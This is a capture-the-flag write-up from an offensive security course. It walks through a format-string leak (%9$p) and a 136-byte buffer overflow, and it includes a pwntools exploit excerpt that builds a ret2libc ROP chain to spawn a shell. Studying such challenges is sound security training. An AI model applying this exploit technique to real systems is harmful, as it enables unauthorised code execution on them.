# Feedback Portal

**Category:** pwn / format-string leak feeding a ret2libc · **Course:** Offensive Security (PoliTo)

## Challenge

`printf(name)` on an unsanitised name field (format-string bug) followed by a second, larger `read()` into a `feedback` buffer.

## Vulnerability

The name field is a format-string vulnerability that can read arbitrary stack slots. On this binary, positional argument `9` holds a libc address left on the stack, giving a leak without needing to first call any PLT function.

## Exploitation

1. Send `%9$p` to leak a raw libc address off the stack.
2. The leaked value sits a fixed distance from a known libc symbol, so the base is `leak - _IO_file_setbuf - 21` (the `-21` is the empirically observed correction onto the symbol).
3. Overflow the `feedback` buffer (offset **136**) with a `pop rdi; ret` ROP chain calling `system("/bin/sh")`, using a gadget located in libc with `ROP(libc)`.

As in `solve.py`:

```python
offset = 136
ret    = 0x000000000040101a          # bare `ret`, for 16-byte stack alignment

# stage 1 — format-string leak
p.sendline(b"%9$p")
leak = int(p.recvline().strip(), 16)
libc.address = leak - libc.sym['_IO_file_setbuf'] - 21

# stage 2 — ret2libc
rop    = ROP(libc)
rdi    = rop.find_gadget(["pop rdi", "ret"])[0]
binish = next(libc.search(b"/bin/sh\x00"))
system = libc.sym['system']

payload = flat(
    b"A" * offset,
    p64(ret),
    p64(rdi),
    p64(binish),
    p64(system),
)
```

## Files

- `main.c` — challenge source
- `feedback_portal` — compiled challenge binary
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
